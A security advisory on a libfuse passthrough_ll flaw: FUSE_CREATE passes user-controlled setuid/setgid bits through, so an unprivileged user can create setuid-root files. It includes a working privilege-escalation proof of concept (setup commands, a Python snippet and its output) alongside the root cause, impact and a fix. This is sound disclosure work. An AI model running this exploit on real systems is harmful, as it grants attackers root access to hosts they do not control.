# passthrough_ll: FUSE_CREATE passes user-controlled S_ISUID/S_ISGID to backing store, enabling local privilege escalation

## Summary

`lo_create()` in libfuse's `passthrough_ll` example forwards the `mode` parameter from `FUSE_CREATE` directly to `openat()` without stripping `S_ISUID` or `S_ISGID` bits. When the daemon runs as root (the standard configuration for `allow_other`), an unprivileged user can create setuid-root files on the backing filesystem and escalate to root.

## Details

In `example/passthrough_ll.c`, `lo_create()` uses the mode from the FUSE request verbatim:

```c
fd = openat(lo_fd(req, parent), name,
            (fi->flags | O_CREAT) & ~O_NOFOLLOW, mode);
```

The `mode` value originates from an unprivileged user's `open(path, O_CREAT|O_WRONLY, 04711)` syscall. The kernel preserves `S_ISUID` in `fuse_create_in.mode` because on a normal filesystem, setting setuid on a file you own only makes it setuid-to-yourself (harmless).

However, `passthrough_ll` runs as root and creates the backing file as `root:root`. The `openat()` call applies `mode=04711` to a root-owned file, producing a setuid-root executable. The daemon then reports `attr.uid=0` and `attr.mode=04711` back to the kernel.

Additionally, `main()` calls `umask(0)`, ensuring no bits are masked by the process umask.

On a mount without `nosuid`, the kernel honors the setuid bit, and any user can execute the file to gain root privileges.

## PoC

Prerequisites:
- `passthrough_ll` built from libfuse source
- Running as root with a backing store directory

```bash
# Terminal 1: Start daemon as root
mkdir -p /tmp/backing /mnt/fuse
./passthrough_ll -o allow_other -o source=/tmp/backing /mnt/fuse

# Terminal 2: As unprivileged user (uid 1000)
python3 -c "
import os
fd = os.open('/mnt/fuse/exploit', os.O_CREAT | os.O_WRONLY | os.O_EXCL, 0o4711)
os.write(fd, open('/usr/bin/id', 'rb').read())  # or any ELF binary
os.close(fd)
"

# Verify on backing store
stat /tmp/backing/exploit
# Shows: mode=4711, uid=0, gid=0, S_ISUID set

# Execute for privilege escalation
/mnt/fuse/exploit
# Runs with euid=0
```

Observed output:
```
Backing store file: mode=4711 uid=0 gid=0
S_ISUID bit: YES
S_ISGID bit: YES (also not filtered)
RESULT: VULNERABLE
```

## Impact

`passthrough_ll` is libfuse's primary example for high-performance FUSE filesystem implementation. It is widely used as a reference and starting point for building production FUSE daemons. The vulnerability pattern — trusting `fuse_create_in.mode` without sanitization — has been replicated in downstream projects that modeled their `create` handler on this example.

Any deployment where `passthrough_ll` (or a derivative) runs as root with `allow_other` and the mount lacks `nosuid` is vulnerable to local privilege escalation from any user with access to the mount.

## Suggested Fix

Strip `S_ISUID` and `S_ISGID` from the mode before passing it to `openat()`:

```c
static void lo_create(fuse_req_t req, fuse_ino_t parent, const char *name,
                      mode_t mode, struct fuse_file_info *fi)
{
    /* Strip setuid/setgid bits — an unprivileged caller must not be able
       to create setuid-root files through the daemon. */
    mode &= ~(S_ISUID | S_ISGID);

    /* ... existing code ... */
    fd = openat(lo_fd(req, parent), name,
                (fi->flags | O_CREAT) & ~O_NOFOLLOW, mode);
```

A more nuanced approach would check the caller's UID from `fuse_req_ctx(req)` and only strip the bits for non-root callers, but unconditional stripping is the safer default for an example program.

---

**Full PoC and scripts**: [GitHub Repository](https://github.com/APEvul-cyber/FUSE_libfuse_vul/tree/main/CREATE_mode_response)
